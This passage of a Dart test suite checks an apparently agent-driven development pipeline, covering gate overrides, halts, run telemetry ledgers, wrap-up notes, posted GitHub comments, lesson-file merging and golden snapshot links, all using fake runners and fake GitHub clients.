          'outside_packages': ['A apps/smriti/lib/x.dart'],
          'forbidden': <String>[],
          'undeclared_images': <String>[],
          'test_drift': <String>[],
        };
      expect(await halt(gates), 1);
      await expectLater(
        overriding('01-01/check').run(),
        gateError('gate verdict'),
      );
    });

    test('does not stop at a halt that a re-run would repeat', () async {
      expect(await halt(failing('red')), 1);
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: FakeGitHub(),
        log: log,
        gateOverride: GateOverride('01-01/red', reason),
      ).run();
      expect(code, 0);
      expect(log.join('\n'), isNot(contains('nothing changed')));
    });
  });

  group('run telemetry', () {
    List<Map<String, Object?>> ledgerOf() => Ledger(paths.ledger('01')).read();

    test('every run is bracketed by run_start and run_end', () async {
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      final kinds = [for (final r in ledgerOf()) r['kind']];
      expect(kinds.first, 'run_start');
      expect(kinds.last, 'run_end');
      expect(ledgerOf().last['exit'], 0);
      expect(kinds.where((k) => k == 'run_start'), hasLength(1));
    });

    test('the wrap-up note carries the launches, the gates and the run '
        'times', () async {
      await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      final note = f.ws.read('docs/specs/topic/runs/chain-01.md');
      expect(
        note,
        allOf(
          contains('active_minutes:'),
          contains('tokens_cache_read:'),
          contains('## Launches'),
          contains('## Gates'),
          contains('| 01-01/red | test-writer |'),
        ),
      );
    });

    group('a halt', () {
      Future<(int, FakeGitHub)> halted() async {
        f.write(
          'docs/specs/topic/chains/01-first/01-01-a.md',
          stepFile(
            id: '01-01',
            extra:
                'goldens: [packages/demo/test/goldens/tile_golden_test.dart]\n',
          ),
        );
        await f.git(['commit', '-qam', 'goldens']);
        await f.git(['push', '-q', 'origin', 'feat-topic']);
        final gh = FakeGitHub();
        final code = await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) {
            if (spec.role == 'implementer') {
              f.write('packages/demo/test/goldens/linux/tile.png', 'forced');
            }
            return defaultAgent(f, spec);
          }),
          gates: FakeGates(),
          gh: gh,
        ).run();
        return (code, gh);
      }

      test(
        'writes the run note to the state dir, which no commit holds',
        () async {
          final (code, _) = await halted();
          expect(code, 1);
          final note = File(paths.runNote('01'));
          expect(note.existsSync(), isTrue);
          expect(note.readAsStringSync(), contains('## Launches'));
          expect(ledgerOf().last, containsPair('exit', 1));
          expect(ledgerOf().last['kind'], 'run_end');
        },
      );

      test('posts the launches and gates in a collapsed block of the '
          'comment', () async {
        final (_, gh) = await halted();
        final comment = gh.posted.firstWhere((t) => t.contains('halted'));
        expect(comment, contains('<details>'));
        expect(comment, contains('| 01-01/red | test-writer |'));
      });
    });

    test(
      'a commit-scope halt of a phase with no step names the phase',
      () async {
        f.write('packages/demo/lib/stray.dart', 'x\n');
        final repo = repoFor(f.ws);
        await expectLater(
          repo.commit(
            subject: 's',
            trailers: {
              'Topic': 'topic',
              'Chain': '01',
              'Step': '',
              'Phase': 'review',
            },
            scope: CommitScope(allowed: (_) => false),
          ),
          throwsA(
            isA<Halt>()
                .having((h) => h.where, 'where', 'review')
                .having((h) => h.step, 'step', ''),
          ),
        );
      },
    );

    group('lessons', () {
      void seedDispute() => File(paths.disputes).writeAsStringSync(
        jsonEncode({
          '01': {
            '01-01': [
              {
                'dispute': {'claim': 'c'},
                'ruling': {'verdict': 'test_wrong', 'reasoning': 'r'},
              },
            ],
          },
        }),
      );

      test('an entry for an unknown audience is dropped on the ledger, not '
          'silently', () async {
        seedDispute();
        await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) {
            if (spec.role == 'lesson-scribe') {
              return result(spec, {
                'entries': [
                  {
                    'audience': 'nobody',
                    'tag': 'general',
                    'what_went_wrong': 'a',
                    'rule': 'b',
                  },
                  {
                    'audience': 'implementer',
                    'tag': 'general',
                    'what_went_wrong': 'c',
                    'rule': 'd',
                  },
                ],
              });
            }
            return defaultAgent(f, spec);
          }),
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run();
        final dropped = ledgerOf().where((r) => r['kind'] == 'lesson_dropped');
        expect(dropped, hasLength(1));
        expect(dropped.single['reason'], contains('nobody'));
        expect(
          f.ws.read('docs/lessons/implementer.md'),
          contains('**Rule:** d'),
        );
      });

      test('a merge agent runs before any lessons file is written', () async {
        seedDispute();
        f.write(
          lessonsPath('implementer'),
          '# Lessons: implementer\n'
          '${[for (var i = 0; i < lessonsFileCap; i++) '- **2026-01-01** · [general] w$i. **Rule:** r$i.'].join('\n')}\n',
        );
        await f.git(['add', '-A']);
        await f.git(['commit', '-q', '-m', 'lessons at cap']);
        await f.git(['push', '-q', 'origin', 'feat-topic']);
        Map<String, Object?> entry(String audience) => {
          'audience': audience,
          'tag': 'general',
          'what_went_wrong': 'w',
          'rule': 'new $audience rule',
        };
        await chainRun(
          f,
          paths,
          runner: FakeRunner((spec) {
            if (spec.role == 'lesson-scribe') {
              return result(spec, {
                'entries': [entry('planner'), entry('implementer')],
              });
            }
            if (spec.env['AGENT_KEY'] == 'wrapup/lessons-merge') {
              return result(spec, {
                'text': '- **2026-01-01** · [general] merged. **Rule:** m.',
              });
            }
            return defaultAgent(f, spec);
          }),
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run();
        expect(ledgerOf().where((r) => r['kind'] == 'halt'), isEmpty);
        expect(f.ws.read(lessonsPath('planner')), contains('new planner rule'));
        expect(f.ws.read(lessonsPath('implementer')), contains('**Rule:** m.'));
        expect(f.ws.read(lessonsPath('planner')), contains('[topic chain 01]'));
      });

      test('nothing to learn launches no scribe', () async {
        final runner = FakeRunner((spec) => defaultAgent(f, spec));
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: FakeGitHub(),
        ).run();
        expect(
          runner.calls.where((c) => c.env['AGENT_KEY'] == 'wrapup/lessons'),
          isEmpty,
        );
      });
    });

    test('a golden two snap commits touch is linked once', () async {
      for (final (id, file) in [
        ('01-01', '01-01-a.md'),
        ('01-02', '01-02-b.md'),
      ]) {
        f.write(
          'docs/specs/topic/chains/01-first/$file',
          stepFile(
            id: id,
            extra:
                'goldens: [packages/demo/test/goldens/tile_golden_test.dart]\n',
          ),
        );
      }
      await f.git(['commit', '-qam', 'goldens']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      var n = 0;
      final gates = FakeGates()
        ..onRun = (args) {
          if (args.first == 'snap') {
            f.write('packages/demo/test/goldens/linux/tile.png', 'v${n++}');
          }
        };
      final gh = FakeGitHub();
      await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: gh,
      ).run();
      final body = gh.posted.lastWhere((t) => t.contains('tile.png'));
      expect(
        RegExp(r'\[packages/demo/test/goldens/linux/tile\.png\]')
            .allMatches(body),
        hasLength(1),
      );
    });
  });
}

/// Records the paths written through [writeAtomic].
class _SpyFileStore extends IoFileStore {
  _SpyFileStore();

  final writes = <String>[];

  @override
  Either<Failure, Unit> writeAtomic(String path, String text) {
    writes.add(path);
    return super.writeAtomic(path, text);
  }
}
